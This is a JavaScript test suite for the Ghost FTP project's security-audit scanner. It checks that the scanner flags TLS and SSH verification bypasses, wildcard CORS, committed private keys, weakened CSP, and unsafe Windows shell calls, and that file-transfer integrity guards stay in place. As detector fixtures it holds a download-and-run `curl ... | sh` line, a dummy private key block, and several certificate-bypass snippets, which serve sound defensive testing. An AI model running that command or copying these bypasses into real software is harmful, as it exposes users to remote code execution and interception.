// Ghost FTP by Brendigo
import assert from "node:assert/strict";
import test from "node:test";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import {trackedSourceFiles,scanDangerous,audit,inspectPlatformSecurityConfig,inspectFreshStagedSftpUpload,inspectWindowsShellSecurity} from "./full-security-code-audit.mjs";

test("detects explicit TLS and SSH trust verification bypasses in shipping paths",()=>{
  const cases=[
    ['ghostftp-desktop/src-tauri/src/session/ftp.rs','danger_accept_invalid_certs(true)',"tls-certificate-bypass"],
    ['tools/ghostftp-runtime/main.go','&tls.Config{InsecureSkipVerify: true}',"tls-certificate-bypass"],
    ['ghostftp-desktop/src-tauri/src/session/ssh.rs','StrictHostKeyChecking=no',"ssh-host-key-bypass"],
    ['tools/ghostftp-installer/main.go','curl -k https://example.invalid',"unsafe-curl-tls"]
  ];
  for(const [path,source,id] of cases)assert.equal(scanDangerous(path,source)[0]?.id,id);
});
test("security inventory covers top-level React and shared component source", () => {
  for (const file of [
    "ghostftp-desktop/src/App.tsx",
    "ghostftp-desktop/src/main.tsx",
    "ghostftp-desktop/packages/file-ui/src/components/FilePanel.tsx",
  ]) {
    assert.equal(
      scanDangerous(file, "console.log(password)")[0]?.id,
      "password-logging",
      file,
    );
  }
});

test("scans shipped Agent daemon and shared wire protocol source", () => {
  for (const path of [
    "ghostftp-desktop/src-tauri/ghostftp-agent-proto/src/delta.rs",
    "ghostftp-desktop/src-tauri/ghostftp-agentd/src/ops.rs",
  ]) {
    assert.equal(
      scanDangerous(path, "danger_accept_invalid_certs(true)")[0]?.id,
      "tls-certificate-bypass",
      path
    );
  }
});

test("never treats human documentation or test fixtures as shipped runtime",()=>{
  assert.deepEqual(scanDangerous("docs/audits/SECURITY.md","curl -k"),[]);
  assert.deepEqual(scanDangerous("ghostftp-desktop/src-tauri/tests/Mock.rs","StrictHostKeyChecking=no"),[]);
  assert.deepEqual(scanDangerous("ghostftp-desktop/src-tauri/src/bridge/tests.rs","danger_accept_invalid_certs(true)"),[]);
  assert.deepEqual(scanDangerous("ghostftp-desktop/src-tauri/src/known_hosts.rs","safe nofollow secure"),[]);
});
test("real repository security gates remain present and no obvious unsafe trust bypass ships",()=>{
  const report=audit();
  assert.ok(report.inventory.sourceFileCount>150);
  assert.deepEqual(report.blockingPatterns,[]);
  assert.deepEqual(report.missingSecurityGuards,[]);
  assert.equal(report.passed,true);
});

test("saved profiles must be reloaded when the desktop starts", () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
  const app = fs.readFileSync(path.join(root, "ghostftp-desktop/src/App.tsx"), "utf8");
  const store = fs.readFileSync(
    path.join(root, "ghostftp-desktop/src/stores/connectionsStore.ts"), "utf8"
  );
  assert.ok(app.includes("useConnections.getState().loadProfiles()"));
  assert.ok(app.includes("Couldn't load saved connections"));
  assert.ok(store.includes("const persisted = await ipc.listProfiles()"));
  assert.ok(store.includes("await ipc.saveProfile(p);"));
  assert.ok(store.includes("await get().loadProfiles();"));
});

test("persisted Agent Bridge authorization remains revocable through Security settings", () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
  const read = (file) => fs.readFileSync(path.join(root, file), "utf8");
  const ui = read("ghostftp-desktop/src/components/Settings.tsx");
  const store = read("ghostftp-desktop/src/stores/bridgeStore.ts");
  const ipc = read("ghostftp-desktop/src/lib/ipc.ts");
  const commands = read("ghostftp-desktop/src-tauri/src/commands.rs");
  const native = read("ghostftp-desktop/src-tauri/src/bridge.rs");
  const bridgeTests = read("ghostftp-desktop/src-tauri/src/bridge/tests.rs");
  const app = read("ghostftp-desktop/src-tauri/src/lib.rs");
  assert.ok(ui.includes("<AgentBridgeSecurityCard/>"), "Agent Bridge controls must stay reachable");
  assert.ok(ui.includes("Confirm revoke all access"), "revocation requires explicit UI confirmation");
  assert.ok(ui.includes("status.policy.allowAll"), "automatic approval must be visible");
  assert.ok(ui.includes("status.enabledSessions"), "live session grants must be visible");
  assert.ok(store.includes("ipc.bridgeRevokeAllAccess()"));
  assert.ok(ipc.includes('invoke<BridgeStatus>("bridge_revoke_all_access")'));
  assert.ok(commands.includes("pub async fn bridge_revoke_all_access"));
  assert.ok(app.includes("commands::bridge_revoke_all_access,"));
  assert.ok(native.includes("pub async fn revoke_all_access"));
  assert.ok(native.includes("config.enabled_profiles.is_empty()"));
  assert.ok(bridgeTests.includes("revoke_all_access_clears_runtime_profiles_and_approval_policy"));
});

test("repository security inventory finds every occurrence and prohibits unsafe browser/CLI bridges", () => {
  const source = [
    "Access-Control-Allow-Origin: *",
    "Access-Control-Allow-Origin: *",
    "-----BEGIN PRIVATE KEY-----\nQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB\n-----END PRIVATE KEY-----",
    "curl https://untrusted.invalid/unsafe.sh | sh"
  ].join("\n");
  const events = scanDangerous("ghostftp-desktop/src-tauri/src/bridge.rs", source);
  assert.equal(events.filter((event) => event.id === "unsafe-local-cors").length, 2);
  assert.ok(events.some((event) => event.id === "private-key-literal"));
  assert.ok(events.some((event) => event.id === "curl-pipe-shell"));
  assert.deepEqual(events.filter((event) => event.id === "unsafe-local-cors").map((event) => event.line), [1, 2]);
});

test("PEM format mention is not mistaken for a committed private key", () => {
  assert.deepEqual(
    scanDangerous("ghostftp-desktop/src-tauri/src/keys.rs",
      '/// OpenSSH uses -----BEGIN OPENSSH PRIVATE KEY----- as a header.'),
    [],
  );
});

test("maintained desktop and Go security configurations fail closed on weakening", () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
  const paths = [
    "ghostftp-desktop/src-tauri/tauri.conf.json",
    "ghostftp-desktop/src-tauri/capabilities/default.json",
    "tools/ghostftp-runtime/security.go",
  ];
  const baseline = Object.fromEntries(paths.map(p => [p, fs.readFileSync(path.join(root,p),"utf8")]));
  assert.deepEqual(inspectPlatformSecurityConfig(baseline), []);
  const weaken = (file, before, after, expected) => {
    assert.ok(baseline[file].includes(before), "test fixture missing: " + file);
    const candidate = {...baseline, [file]: baseline[file].replace(before, after)};
    assert.ok(inspectPlatformSecurityConfig(candidate).some(x => x.path === file && x.required.includes(expected)),
      "weakening undetected: " + file + " " + expected);
  };
  weaken(paths[0], "requireSignedVersion\": true", "requireSignedVersion\": false", "signed updater");
  weaken(paths[0], "script-src 'self'", "script-src *", "strict CSP");
  weaken(paths[1], '"dialog:default"', '"shell:allow-execute"', "without broad shell");
  weaken(paths[2], 'dec.Decode(&struct{}{})', 'decoderSkipsExtraJSON()', "Go local runtime");
});

test("native desktop upload/download integrity guards are required across SFTP and FTP/FTPS", () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
  const transfer = fs.readFileSync(path.join(root, "ghostftp-desktop/src-tauri/src/transfer.rs"), "utf8");
  const transferTests = fs.readFileSync(path.join(root, "ghostftp-desktop/src-tauri/src/transfer/tests.rs"), "utf8");
  const httpTests = fs.readFileSync(path.join(root, "ghostftp-desktop/src-tauri/src/transfer/http_length_integrity_tests.rs"), "utf8");
  const integrity = fs.readFileSync(path.join(root, "ghostftp-desktop/src-tauri/src/transfer/integrity.rs"), "utf8");
  for (const guard of [
    'verify_committed_length("SFTP download"',
    'verify_committed_length("SFTP upload"',
    'verify_committed_length("FTP download"',
    'FtpTransferControl::Continue => verify_committed_length(',
    'completed_transfer_size(transfer.size, transfer.transferred).map(|_| ())',
    'sync SFTP download staging file',
    'sync FTP download staging file',
    'verify_download_writer(&writer, record.transferred).await',
    '.promote(&working_path, &final_path, &id, allow_replace, &writer)',
    'verify_download_writer(output, size).await?',
    '.promote_delta(&out_path, local_path, output)',
    'original_download_writer_survives_path_substitution()',
    'every_protocol_download_staging_requires_exact_bytes_and_durable_file()',
    'fn ftp_ftps_sftp_downloads_cannot_confirm_truncated_or_oversized_streams()',
    'transfer.error = Some(safe_transfer_failure(&error).to_string())',
    'remote_errors_never_persist_authorization_headers_or_signed_urls()',
    'old_diagnostic_rewritten',
    'INTERRUPTED_TRANSFER_MESSAGE',
    'async fn mark_canceled(',
    'self.mark_canceled(id).await',
    'async fn finish_transfer(',
    'async fn reset_for_retry(',
    'let _ledger = self.ledger_serial.lock().await;',
    'if is_terminal_transfer_status(transfer.status)',
    'canceled_transfer_is_never_resurrected_by_late_completion_or_progress()',
    'completed_row_and_sqlite_ledger_reject_stale_progress_after_success()',
  ]) {
    const source = (
      ['verify_committed_length("FTP download"', 'fn ftp_ftps_sftp_downloads_cannot_confirm_truncated_or_oversized_streams()',
         'remote_errors_never_persist_authorization_headers_or_signed_urls()'].includes(guard) ? httpTests
      : ['every_protocol_download_staging_requires_exact_bytes_and_durable_file()',
         'original_download_writer_survives_path_substitution()',
         'canceled_transfer_is_never_resurrected_by_late_completion_or_progress()',
         'completed_row_and_sqlite_ledger_reject_stale_progress_after_success()'].includes(guard) ? transferTests
      : transfer
    );
    assert.ok(source.includes(guard), "Transfer completion safety guard was removed: " + guard);
  }
  // Do not silently mark known-size short results done or replace real
  // progress with the guessed initial size.
  const finalizerStart = transfer.indexOf("async fn finalize(");
  const finalizerEnd = transfer.indexOf("\n#[cfg(test)]", finalizerStart);
  const finalizer = transfer.slice(finalizerStart, finalizerEnd);
  assert.ok(finalizerStart > 0 && finalizerEnd > finalizerStart);
  assert.ok(!finalizer.includes('t.transferred = t.size;'),
    "Unsafe forced 100% transfer completion remains in native finalize");
});

test("paused Windows/Linux transfers cannot silently trust a same-length remote prefix", () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
  const transfer = fs.readFileSync(path.join(root, "ghostftp-desktop/src-tauri/src/transfer.rs"), "utf8");
  const helper = transfer.slice(transfer.indexOf("async fn byte_equal_prefix<"), transfer.indexOf("/// Use only for providers", transfer.indexOf("async fn byte_equal_prefix<")));
  assert.match(helper, /while remaining > 0/);
  assert.match(helper, /local\s*\.read_exact/);
  assert.match(helper, /remote\s*\.read_exact/);
  assert.match(helper, /left\[\.\.count\] != right\[\.\.count\]/);
  for (const contract of [
    "byte_equal_prefix(&mut prior, &mut remote_file, resume_offset).await?",
    "agent_remote_prefix_matches(session, remote_path, local_path, offset).await?",
    "resume_prefix_requires_full_byte_identity_including_same_size_replacement()",
  ]) {
    const source = contract === "resume_prefix_requires_full_byte_identity_including_same_size_replacement()"
      ? fs.readFileSync(path.join(root, "ghostftp-desktop/src-tauri/src/transfer/tests.rs"), "utf8")
      : transfer;
    assert.ok(source.includes(contract), "Verified resume guard missing: " + contract);
  }
  const supports = transfer.slice(
    transfer.indexOf("fn supports_byte_resume(session: &Session)"),
    transfer.indexOf("/// Stat a path on a Ghost FTP Agent daemon"),
  );
  assert.ok(supports.includes("Session::Ssh(_) | Session::Agent(_)"));
  assert.ok(!supports.includes("Session::Ftp(_)"), "Length-only FTP resume must be disabled");
  // Uploads use a fresh UUID staging name on every attempt; unlike SFTP
  // downloads or Agent transfers, there is no verified remote prefix to reuse.
  assert.deepEqual(inspectFreshStagedSftpUpload(transfer), []);
  const sshStart = transfer.indexOf("    async fn run_ssh_upload(");
  const sshEnd = transfer.indexOf("\n}\n\nimpl TransferManager {", sshStart);
  const sshUpload = transfer.slice(sshStart, sshEnd);
  assert.ok(!sshUpload.includes("resume_offset"));
  assert.ok(!sshUpload.includes("requested_offset"));
  for (const [remove, label] of [
    ["t.transferred = 0;", "zero-reset"],
    ["OpenFlags::WRITE | OpenFlags::CREATE | OpenFlags::EXCLUDE", "exclusive creation"],
    ["source_snapshot.verify(&source_after)?;", "local source integrity"],
  ]) {
    assert.ok(sshUpload.includes(remove), "fixture guard missing: " + label);
    const weakenedWorker = sshUpload.replace(remove, "/* intentionally weakened " + label + " */");
    const weakened = transfer.slice(0, sshStart) + weakenedWorker + transfer.slice(sshEnd);
    assert.ok(inspectFreshStagedSftpUpload(weakened).length > 0,
      "Staged SFTP safety weakening undetected: " + label);
  }
  const injectedWorker = sshUpload.replace(
    "let mut transferred: u64 = 0;",
    "let mut transferred: u64 = resume_offset;",
  );
  const injected = transfer.slice(0, sshStart) + injectedWorker + transfer.slice(sshEnd);
  assert.ok(inspectFreshStagedSftpUpload(injected).some(x => x.includes("offset")),
    "Old remote offset reuse must fail the security gate");
});

test("Windows shell and deep-link checks reject search-path hijacking and weakened limits", () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
  const files = [
    "ghostftp-desktop/src-tauri/src/windows_process.rs",
    "ghostftp-desktop/src-tauri/src/lib.rs",
    "ghostftp-desktop/src-tauri/src/editor.rs",
    "ghostftp-desktop/src-tauri/src/deeplink.rs",
    "ghostftp-desktop/src-tauri/src/terminal.rs",
  ];
  const baseline = Object.fromEntries(files.map(f => [f, fs.readFileSync(path.join(root, f), "utf8")]));
  assert.deepEqual(inspectWindowsShellSecurity(baseline), []);
  const attempt = (file, oldText, replacement, needle) => {
    assert.ok(baseline[file].includes(oldText));
    const weakened = {...baseline, [file]: baseline[file].replace(oldText, replacement)};
    assert.ok(inspectWindowsShellSecurity(weakened).some(x => x.path === file && x.required.includes(needle)));
  };
  attempt(files[0], "ShellExecuteW(", "disallowedShellCall(", "ShellExecuteW");
  attempt(files[0], "CoInitializeEx(", "noComSetup(", "CoInitializeEx");
  attempt(files[1], "open_with_shell(std::ffi::OsStr::new(&url))", "unsafeOpen(&url)", "open_with_shell");
  attempt(files[2], "open_with_shell(path.as_os_str())", "unsafeOpen(path)", "open_with_shell");
  attempt(files[3], "index >= MAX_DEEP_LINK_PARAMETERS", "false", "MAX_DEEP_LINK_PARAMETERS");
  attempt(files[4], "stdout_decoder.push(data)", "String::from_utf8_lossy(data)", "stdout_decoder");
  attempt(files[2], "open_with_shell(path.as_os_str())",
    'Command::new("rundll32.exe").spawn()', "Do not search Windows PATH");
});


test("native C credential bridge and acceptance harnesses are included in the security inventory", () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
  const files = trackedSourceFiles(root);
  for (const file of [
    "ghostftp-desktop/src-tauri/src/credentials/native_vault_candidate.c",
    "tools/native-vault/direct-secret-service.c",
    "tools/native-vault/failure-probe.c",
  ]) assert.ok(files.includes(file), file);
  assert.ok(audit(root).inventory.byExtension.c >= 3);
  assert.equal(scanDangerous("ghostftp-desktop/src-tauri/src/credentials/native_vault_candidate.c", "curl --insecure https://example.invalid")[0]?.id, "unsafe-curl-tls");
});


test("manual update discovery has no install authority and rejects unbounded or redirected metadata", () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
  const source = fs.readFileSync(path.join(root, "ghostftp-desktop/src-tauri/src/manual_update.rs"), "utf8");
  for (const guard of [".https_only(true)", "Policy::none()", "MAX_RESPONSE - body.len()", "offered > installed", "deny_unknown_fields"]) assert.ok(source.includes(guard), guard);
  for (const forbidden of ["Command::new(", "download_and_install(", "danger_accept_invalid_certs(true)"]) assert.ok(!source.includes(forbidden), forbidden);
});

test("update portal PHP belongs to the shipping security scan", () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
  const files = trackedSourceFiles(root);
  for (const file of [
    "update.ghostftp.com/catalog.php", "update.ghostftp.com/index.php",
    "update.ghostftp.com/manual-version.php", "update.ghostftp.com/updates/index.php",
  ]) {
    assert.ok(files.includes(file), file);
    for (const source of ["curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false)", "CURLOPT_SSL_VERIFYHOST => 0"]) {
      assert.equal(scanDangerous(file, source)[0]?.id, "php-tls-verification-bypass");
    }
    assert.deepEqual(scanDangerous(file, "CURLOPT_SSL_VERIFYHOST => 2"), []);
  }
});
